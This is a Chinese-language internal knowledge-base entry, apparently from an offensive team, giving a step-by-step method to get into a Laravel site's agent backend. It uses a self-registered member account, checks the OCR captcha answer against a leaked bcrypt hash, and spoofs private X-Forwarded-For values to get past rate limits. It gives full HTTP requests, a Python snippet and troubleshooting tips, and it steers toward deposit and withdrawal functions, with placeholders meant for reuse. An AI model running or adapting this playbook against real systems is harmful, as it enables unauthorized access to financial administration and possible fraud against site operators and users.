# 代理后台登录双向信任缺陷：普通会员账号 → 完整代理后台会话

> 与同目标既有条目的关键区别（不要混淆）：
> - kb#780（主后台 /admin/door-<随机>/login）：captcha 可 OCR、IP 频控可代理池轮换，但结论是**口令被墙**（未命中）。
> - kb#787（代理后台入口暴露）：证明入口 + captcha/频控两层可破，同样停在**口令被墙**。
> - **本条目（kb-finding 514）**：不再是喷洒口令，而是发现**代理后台登录接口信任普通会员账号** —— 自助注册一个免验证码的会员号，用其实名口令直接登入代理后台拿到完整会话。口令墙从"猜不出"变成"不需要猜"。这是前两条的结论修正/升级。

## 前置条件
- 目标为自研 Laravel 站群（会员 API `/api/member/*` 与代理后台 `/index.php/agent/*` 同源同库）。
- 能访问目标站群前台注册接口（本次为 https://target182.example.com，三域名 .com/.shop/.top 同源）。
- 工作机具备 `ddddocr` 与 `bcrypt`（`pip install ddddocr bcrypt`）。
- 无需任何真实运营者/管理员凭据。

## 复现步骤

### 1) 自助注册普通会员（服务端不校验验证码）
```
POST https://<前台域名>/api/member/register HTTP/1.1
Content-Type: application/json
Referer: https://<前台域名>/

{"name":"t9731295969","phone":"9731295969","password":"Abc12345x","password_confirmation":"Abc12345x","qk_pwd":"123456","register_site":"https://<前台域名>","is_mobile":1,"lang":"th","currency":"THB","dial_code":"66"}
```
判据：`200 {"status":"success","code":200,"message":"การลงทะเบียนสำเร็จ","token":"eyJ..."}`。
注意：注册返回的 token 用于其他接口会 401，需再走一次登录拿 access_token（步骤 2）——但**代理后台登录并不需要 access_token**，用 `name/password` 明文口令即可。

### 2)（可选）会员登录取 access_token（用于 /api/auth/me 等会员面验证）
```
POST https://<前台域名>/api/member/login
Content-Type: application/json

{"name":"t9731295969","password":"Abc12345x"}
```
判据：`200 {"status":"success","code":200,"access_token":"eyJ..."}`。

### 3) 取代理后台登录页、_token、验证码 cid
```
GET https://<代理后台域名>/index.php/agent/login
User-Agent: <浏览器 UA>
X-Forwarded-For: 10.92.238.161
```
页面（约 9872B HTML）含：`<input name="_token" value="...">`，字段 `name/password/captcha`，验证码 `src=/index.php/captcha/flat?<cid>`。用同一 Cookie jar 保存会话。

### 4) 取验证码并以 bcrypt 离线自校验 OCR 结果（关键——避免盲打耗轮次）
验证码端点同时把 **bcrypt 答案哈希** 明文下发：
```
GET https://<代理后台域名>/captcha/api/flat?<cid>
X-Forwarded-For: 10.92.238.161
```
响应：`200 {"sensitive":false,"key":"$2y$10$...","img":"data:image/png;base64,iVBORw0..."}`

```python
import base64, ddddocr, bcrypt
ocr = ddddocr.DdddOcr(show_ad=False)
ans = ocr.classification(base64.b64decode(img_b64)) # e.g. '1912'
assert bcrypt.checkpw(ans.encode, key.encode) # True => OCR 正确才提交；False 重取图
```
> 这是本条目相对 kb#780/787 的实测增益：OCR 结果可在本地用下发的 bcrypt 哈希**先自校验**，确认无误再提交，一次登录必过验证码，不被「验证码错误」空耗。

### 5) 用普通会员口令登入代理后台（伪造私网 XFF 绕 429）
```
POST https://<代理后台域名>/index.php/agent/login
Content-Type: application/x-www-form-urlencoded
X-Requested-With: XMLHttpRequest
X-Forwarded-For: 10.92.238.161

_token=<token>&name=t9731295969&password=XXXXXXXX&captcha=1912
```
判据：`200 {"status":"success","code":200,"message":"登录成功","url":"https://<代理后台域名>/index.php/agent/main"}`，并 `Set-Cookie: PHPSESSID=XXXXXXXXXXXXXXXXXXXXXXXXXX
对照组：同一请求 `X-Forwarded-For: 10.0.0.1` → `429`；换 `10.92.238.161` → `200`。证明频控按 XFF 计键、伪造私网值即可绕（无需代理池换真出口 IP）。

### 6) 验证会话有效性 + 枚举后台管理面
```
GET https://<代理后台域名>/index.php/agent/main
Cookie: PHPSESSID=XXXXXXXXXXXXXXXXXXXXXXXXXX
X-Forwarded-For: 10.92.238.161
```
判据：`200 17634B`，菜单链接：
- /index.php/agent/agentmember/index
- /index.php/agent/offlinedrawing/index
- /index.php/agent/offlinemoneylog/index
- /index.php/agent/offlinerecharge/index
- /index.php/agent/total_sy/index（+ indexajax）
- /index.php/agent/memberoffline/allagent

各页 GET 均 200（9483~25754B）→ 已取得完整代理后台管理面（下级代理/会员/线下存取款流水/额度等资金相关功能）。

## 判据汇总
| 现象 | 含义 |
|-|-|
| 步骤 5 返回 `{"status":"success","message":"登录成功","url":".../agent/main"}` + Set-Cookie z_club_session | 会员账号等价管理员，**越权成立** |
| `422 用户名或密码错误` | 该账号/口令不对（或账号非本库），换自注册号；说明录入正确 |
| `429 请勿频繁操作` | 换伪造私网 XFF 值（10.x / 172.16-31.x / 192.168.x）重试 |
| 「验证码错误」 | 未做 bcrypt 自校验就提交，OCR 错；按步骤 4 先本地校验 |
| 登录成功但 /agent/main 302 回 login | 会话未带全（z_club_session 与 XSRF-TOKEN 都要带，且 Cookie 域/路径对） |

## 失败时的常见原因
- **账号体系不共库**：个别站群会员库与代理后台库分离，会员号登不进代理后台 —— 此时退回 kb#780/787 的口令喷洒法。
- 一直 429 换 XFF 无效：极少数部署按真实 TCP 源 IP 计键，改用代理池轮换真出口 IP（见 kb#780）。
- bcrypt 自校验恒 False：图与 key 未成套取（须同一次 `/captcha/api/flat?<cid>` 返回的 img 与 key 配对），或 cid 已过期需重取登录页。
- 419/CSRF：`_token` 过期，重新 GET 登录页刷新并按同一 Cookie jar 提交。

## 价值 / 后续
- 绕过"口令墙"的最短路径：不需要任何真实凭据，自建会员号即拿完整代理后台，大幅缩短到资金链路的距离。
- 拿到后台后重点看：offlinedrawing / offlinerecharge / offlinemoneylog（线下存取款，资金下发相关）、agentmember/agentmember 下级代理与会员、total_sy 统计。
- 客户名与无关域名已去除；前台域名/代理后台域名按占位替换即可复用。
